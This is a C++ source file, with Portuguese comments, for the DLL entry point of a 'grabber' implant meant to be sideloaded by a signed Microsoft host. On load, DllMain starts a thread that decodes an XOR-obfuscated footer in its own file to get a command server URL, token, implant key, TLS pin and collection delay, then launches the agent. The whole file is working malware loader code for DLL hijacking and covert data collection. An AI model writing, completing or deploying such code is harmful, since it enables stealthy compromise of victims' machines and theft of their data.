// language: C++, file: sideload_entry.cpp, target: Windows x64
// Variante do agente para entrega por host Microsoft assinado (sideload).
// O DllMain abre um thread que le a config do rodape do proprio DLL (mesmo
// formato do EXE por mensalista) e chama AgentMain em modo agent. Sem rodape,
// aceita GRABBER_AGENT_SERVER_URL/TOKEN do ambiente para ensaio.
#include <windows.h>

#include <cstdint>
#include <cstring>
#include <iterator>
#include <string>

#include "../pe_tail.h"

extern "C" __declspec(dllexport) int AgentMain();

namespace {

constexpr unsigned char kBuildMagic[8] = {0x8E, 0x31, 0xC7, 0x52,
                                          0x0B, 0xA4, 0x6F, 0xD9};

void xor_config(unsigned char* data, size_t length) {
    for (size_t i = 0; i < length; ++i) {
        data[i] = static_cast<unsigned char>(
            data[i] ^ static_cast<unsigned char>((i * 167u + 0x5Au) & 0xFFu));
    }
}

std::string json_field(const std::string& json, const char* key) {
    const std::string needle = std::string("\"") + key + "\":";
    size_t at = json.find(needle);
    if (at == std::string::npos) return {};
    at += needle.size();
    while (at < json.size() && (json[at] == ' ' || json[at] == '\t')) ++at;
    if (at >= json.size() || json[at] != '"') return {};
    ++at;
    std::string out;
    while (at < json.size() && json[at] != '"') {
        if (json[at] == '\\' && at + 1 < json.size()) ++at;
        out.push_back(json[at]);
        ++at;
    }
    return out;
}

std::wstring widen_ascii(const std::string& text) {
    if (text.empty()) return {};
    const int need = MultiByteToWideChar(CP_UTF8, 0, text.data(),
                                         static_cast<int>(text.size()), nullptr, 0);
    if (need <= 0) return {};
    std::wstring out(static_cast<size_t>(need), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, text.data(), static_cast<int>(text.size()),
                        out.data(), need);
    return out;
}

bool own_path(std::wstring& path) {
    HMODULE self = nullptr;
    if (!GetModuleHandleExW(GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS |
                                GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
                            reinterpret_cast<LPCWSTR>(&own_path), &self)) {
        return false;
    }
    std::wstring buffer(MAX_PATH, L'\0');
    for (;;) {
        const DWORD copied = GetModuleFileNameW(self, buffer.data(),
                                                static_cast<DWORD>(buffer.size()));
        if (!copied) return false;
        if (copied < buffer.size()) {
            buffer.resize(copied);
            path = buffer;
            return true;
        }
        buffer.resize(buffer.size() * 2);
    }
}

bool read_own_config(std::wstring& server, std::wstring& token,
                     std::wstring& implant_key, std::wstring& pin,
                     std::wstring& collect_delay) {
    std::wstring path;
    if (!own_path(path)) return false;
    HANDLE file = CreateFileW(path.c_str(), GENERIC_READ,
                              FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                              nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER size = {};
    if (!GetFileSizeEx(file, &size) || size.QuadPart < 12) {
        CloseHandle(file);
        return false;
    }
    unsigned long long footer_offset = 0;
    if (!pe_tail::find_footer(file, static_cast<unsigned long long>(size.QuadPart),
                              footer_offset) ||
        footer_offset < 4) {
        CloseHandle(file);
        return false;
    }
    LARGE_INTEGER at = {};
    at.QuadPart = static_cast<LONGLONG>(footer_offset);
    unsigned char lenbuf[4] = {};
    DWORD read = 0;
    if (!SetFilePointerEx(file, at, nullptr, FILE_BEGIN) ||
        !ReadFile(file, lenbuf, sizeof(lenbuf), &read, nullptr) || read != 4) {
        CloseHandle(file);
        return false;
    }
    const unsigned int length = static_cast<unsigned int>(lenbuf[0]) |
                                (static_cast<unsigned int>(lenbuf[1]) << 8) |
                                (static_cast<unsigned int>(lenbuf[2]) << 16) |
                                (static_cast<unsigned int>(lenbuf[3]) << 24);
    if (length == 0 || length > 8192 || footer_offset < length) {
        CloseHandle(file);
        return false;
    }
    std::string json(length, '\0');
    at.QuadPart = static_cast<LONGLONG>(footer_offset - length);
    if (!SetFilePointerEx(file, at, nullptr, FILE_BEGIN) ||
        !ReadFile(file, json.data(), length, &read, nullptr) || read != length) {
        CloseHandle(file);
        return false;
    }
    CloseHandle(file);
    xor_config(reinterpret_cast<unsigned char*>(json.data()), json.size());
    server = widen_ascii(json_field(json, "s"));
    token = widen_ascii(json_field(json, "t"));
    implant_key = widen_ascii(json_field(json, "k"));
    pin = widen_ascii(json_field(json, "p"));
    collect_delay = widen_ascii(json_field(json, "d"));
    return !server.empty() && !token.empty();
}

DWORD WINAPI agent_thread(LPVOID) {
    // O loader do Windows ainda esta com o lock; espera o DllMain retornar
    // antes de chamar AgentMain (que inicializa CRT/COM/WMI).
    Sleep(500);
    std::wstring server, token, implant_key, pin, collect_delay;
    if (read_own_config(server, token, implant_key, pin, collect_delay)) {
        SetEnvironmentVariableW(L"GRABBER_AGENT_SERVER_URL", server.c_str());
        SetEnvironmentVariableW(XOBFW(L"GRABBER_AGENT_TOKEN"), token.c_str());
        if (!implant_key.empty()) {
            SetEnvironmentVariableW(L"GRABBER_IMPLANT_KEY", implant_key.c_str());
        }
        SetEnvironmentVariableW(L"GRABBER_COLLECT_DELAY_SECONDS",
                                collect_delay.empty() ? nullptr : collect_delay.c_str());
        SetEnvironmentVariableW(L"GRABBER_TLS_PIN", pin.empty() ? nullptr : pin.c_str());
        SetEnvironmentVariableW(L"GRABBER_CHILD_MODE", L"agent");
        AgentMain();
        return 0;
    }
    wchar_t env_server[2048] = {};
    wchar_t env_token[2048] = {};
    if (GetEnvironmentVariableW(L"GRABBER_AGENT_SERVER_URL", env_server,
                                static_cast<DWORD>(std::size(env_server))) > 0 &&
        GetEnvironmentVariableW(XOBFW(L"GRABBER_AGENT_TOKEN"), env_token,
                                static_cast<DWORD>(std::size(env_token))) > 0) {
        SetEnvironmentVariableW(L"GRABBER_CHILD_MODE", L"agent");
        AgentMain();
    }
    return 0;
}

}  // namespace

BOOL WINAPI DllMain(HINSTANCE instance, DWORD reason, LPVOID) {
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(instance);
        HANDLE thread = CreateThread(nullptr, 0, agent_thread, nullptr, 0, nullptr);
        if (thread) CloseHandle(thread);
    }
    return TRUE;
}
